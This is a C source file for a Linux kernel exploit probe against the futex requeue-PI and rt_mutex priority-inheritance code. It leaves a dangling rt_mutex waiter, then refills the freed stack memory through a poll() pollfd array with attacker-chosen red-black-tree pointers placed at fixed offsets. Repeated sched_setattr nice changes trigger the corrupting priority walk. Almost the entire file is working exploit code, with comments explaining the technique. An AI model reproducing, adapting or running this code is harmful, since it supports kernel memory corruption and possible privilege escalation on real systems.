/* rb_probe2: attack the requeue==false condition.
 *
 * rt_mutex_adjust_prio_chain bails out of the [11] requeue section (so
 * rt_mutex_dequeue_pi -> rb_erase_cached never runs) when
 *   rt_mutex_waiter_equal(waiter, task_to_waiter(task))
 * is true, i.e. waiter->prio == task->prio.
 *
 * The walk reads task->prio at entry.  If we change T's nice BETWEEN the
 * waiter being enqueued and the walk starting, the waiter keeps the old prio
 * while task->prio is new -> not equal -> requeue stays true.
 *
 * Ordering here:
 *   1. T parks in WAIT_REQUEUE_PI
 *   2. main: CMP_REQUEUE_PI -> -EDEADLK, waiter dequeued (still dangling ptr)
 *   3. main: sched_setattr(T, nice=+X)   <- changes task->prio, and ALSO runs
 *      rt_mutex_adjust_pi(T) which is our trigger
 *
 * So the same sched_setattr both changes the priority and triggers the walk.
 * The subtlety: __sched_setscheduler calls rt_mutex_adjust_pi AFTER updating
 * prio, so the walk already sees the new task->prio against the old
 * waiter->prio.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;
static uint64_t g_parent, g_right;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    struct pollfd fds[30];
    memset(fds, 0, sizeof fds);
    uint8_t *b = (uint8_t *)fds;
    *(uint64_t *)(b + 0xe0) = g_parent;    /* waiter->pi_tree.__rb_parent_color */
    *(uint64_t *)(b + 0xe8) = g_right;     /* waiter->pi_tree.rb_right */
    poll(fds, 30, 0);

    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static long setnice(int tid, int nice)
{
    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = nice;
    return syscall(__NR_sched_setattr, tid, &a, 0);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_parent = (argc > 1) ? strtoull(argv[1], NULL, 0) : 0xdead0000dead0000ULL;
    g_right  = (argc > 2) ? strtoull(argv[2], NULL, 0) : 0xbeef0000beef0000ULL;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    printf("[r2] parent=%#llx right=%#llx\n",
           (unsigned long long)g_parent, (unsigned long long)g_right);

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[r2] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 400 && !g_back; i++)
        usleep(5000);
    printf("[r2] T back=%d\n", g_back);

    /* Trigger with a priority CHANGE so waiter->prio != task->prio. */
    for (int i = 0; i < 3; i++) {
        int nice = (i & 1) ? 18 : 19;
        errno = 0;
        long sr = setnice(g_tid, nice);
        printf("[r2] setnice(%d) -> %ld errno=%d\n", nice, sr, errno);
    }
    printf("[r2] SURVIVED\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
